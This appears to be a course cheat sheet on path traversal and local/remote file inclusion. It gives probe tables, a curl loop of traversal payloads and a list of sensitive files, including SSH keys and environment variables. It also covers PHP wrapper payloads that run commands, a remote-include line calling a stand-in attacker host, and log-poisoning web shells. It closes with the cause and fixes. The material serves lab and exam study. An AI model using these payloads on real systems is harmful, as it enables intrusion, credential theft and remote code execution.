# Path traversal & File Inclusion (CWE-22, CWE-98)

**Signs**: `?file=report.pdf`, `?page=about`, `?lang=en`, `?template=`, `/download/<name>`,
`/static/<path>`, image loaders. Error messages like `No such file: /var/www/pages/x.php`.

## 0. Is it vulnerable? (before any payload)
The question is: **does my value reach `open()` as a path, or is it looked up in a list?**

| Send | You see | Means |
|---|---|---|
| `file=memo.txt` (a real one, from the app's own links) | the memo | baseline |
| `file=nope.txt` | error **with a path** (`No such file: /srv/docs/nope.txt`) | it's a filesystem path, and you now know the base folder |
| `file=./memo.txt` | the memo again | value goes straight to the filesystem → traversal very likely |
| `file=xyz/../memo.txt` | the memo again | `..` is resolved → confirmed |
| `file=/etc/passwd` | `root:x:0:0:` | absolute paths accepted (`os.path.join(base, "/etc/passwd")` drops the base!) |
| `file=../../../../etc/passwd` | `root:x:0:0:` | relative traversal works |
| `./memo.txt` → "not found" | | name is looked up in a list/DB → probably not LFI; try IDOR on the id instead |

Then read the flag directly: `file=/flag/flag` (the usual place in this course), `/flag.txt`,
`/proc/self/environ`. If only names (no `/`) are allowed: `....//`, `%2e%2e%2f`, `..%252f`.

## 1. Traversal probes
```bash
for p in '../../../../etc/passwd' '....//....//....//etc/passwd' '..%2f..%2f..%2fetc%2fpasswd' \
         '%2e%2e%2f%2e%2e%2f%2e%2e%2fetc%2fpasswd' '..%252f..%252f..%252fetc%252fpasswd' \
         '/etc/passwd' '..\..\..\windows\win.ini' '../../../../etc/passwd%00' ; do
  echo "== $p"; curl -s "$T/view?file=$p" | head -3; done
ffuf -u "$T/view?file=FUZZ" -w wordlists/fuzz/lfi-jhaddix.txt -fs <baseline> -mc 200
```
Bypasses: nested `....//`, URL/double encoding, absolute paths, prefix kept (`/var/www/images/../../../etc/passwd`),
forced suffix (`.php` appended → null byte `%00` on old PHP, or target `.php` files), `/./`, case.

## 2. What to read
`/flag/flag`, `/flag.txt`, `/etc/lab_flag`, `/proc/self/environ` (FLAG env), `/proc/self/cmdline`,
`/proc/self/cwd/app.py`, app source (`app.py`, `config.php`, `.env`), `/etc/passwd` (users),
`/home/<u>/.ssh/id_rsa`, `/var/log/apache2/access.log`.

## 3. PHP wrappers (include/require)
```
?page=php://filter/convert.base64-encode/resource=index      # read PHP source (base64)
?page=php://filter/convert.base64-encode/resource=/flag/flag
?page=data://text/plain;base64,PD9waHAgc3lzdGVtKCdpZCcpOz8+   # RCE if allow_url_include
?page=php://input   (POST body: <?php system('id'); ?>)
?page=expect://id
?page=http://YOUR_IP/shell.txt                                # RFI if allow_url_include=On
```

## LFI → RCE
- **Log poisoning**: send `User-Agent: <?php system($_GET['c']); ?>`, then include
  `/var/log/apache2/access.log&c=id` (or `/proc/self/fd/N`, nginx logs).
- Include an uploaded file (avatar with PHP inside) → [file-upload](file-upload.md).
- Session files: put PHP in a session var, include `/var/lib/php/sessions/sess_<PHPSESSID>`.
- PHP filter chains (no upload needed): `php_filter_chain_generator.py`.

Seen in: midterm `mt9` (Document Viewer: `/view?file=` → `file=/flag/flag` directly →
[playbook](../challenges/midterm-2026/mt9-document-viewer/README.md)), DVWA/bWAPP/Mutillidae "File Inclusion" / "Directory Traversal" labs.

## Why it happens
A file path is built from user input (`?page=`, `?file=`) and the app doesn't confine it to one
folder. `../` climbs out of the folder, absolute paths are accepted, and with PHP `include` wrappers
(`php://filter`, `data://`) reading becomes code execution.
```python
return open(os.path.join("templates/pages", request.args["page"])).read()   # page = "../../../../etc/passwd"
```
(`os.path.join` with an absolute second argument even drops the base: `join("pages", "/etc/passwd")`.)

## Fix
- Allowlist of names (`{"about": "about.html"}`), or resolve and check the prefix:
  `p = (BASE / name).resolve(); assert p.is_relative_to(BASE)`.
- PHP: `allow_url_include=Off`, `open_basedir`; never `include` user input.

**Explain it (exam)**: "Path traversal (CWE-22) / local file inclusion (CWE-98): the `page` parameter is
joined to the pages folder without normalisation, so `../../../../flag` reads files outside it. Fix:
allowlist or canonicalise and check the base directory."
